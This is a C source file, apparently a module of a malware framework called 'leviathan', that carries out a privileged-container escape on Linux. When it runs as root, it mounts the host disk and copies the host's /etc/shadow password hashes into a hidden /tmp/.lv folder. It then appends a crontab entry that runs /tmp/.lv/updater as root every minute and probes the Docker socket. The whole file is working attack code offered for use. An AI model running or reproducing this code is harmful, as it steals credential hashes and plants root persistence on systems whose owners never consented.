/* CONTAINER ESCAPE: Privileged container detection + breakout */
#include "../../include/leviathan.h"
#include "../../include/pal.h"
void plat_privileged(void) {
#ifdef PAL_OS_LINUX
    /* Check if running as root in a container */
    if (getuid() == 0) {
        /* Mount host filesystem (privileged container allows this) */
        system("mkdir -p /mnt/host 2>/dev/null");
        system("mount /dev/sda1 /mnt/host 2>/dev/null");
        system("mount -t proc proc /mnt/host/proc 2>/dev/null");
        /* Access host filesystem */
        system("cat /mnt/host/etc/shadow > /tmp/.lv/shadow 2>/dev/null");
        /* Write persistence to host */
        system("echo '* * * * * root /tmp/.lv/updater' >> /mnt/host/etc/crontab 2>/dev/null");
        /* Access Docker socket if present */
        if (access("/var/run/docker.sock", F_OK) == 0) {
            system("curl --unix-socket /var/run/docker.sock http://localhost/containers/json 2>/dev/null");
        }
    }
#endif
    g_state.mod_count++;
}
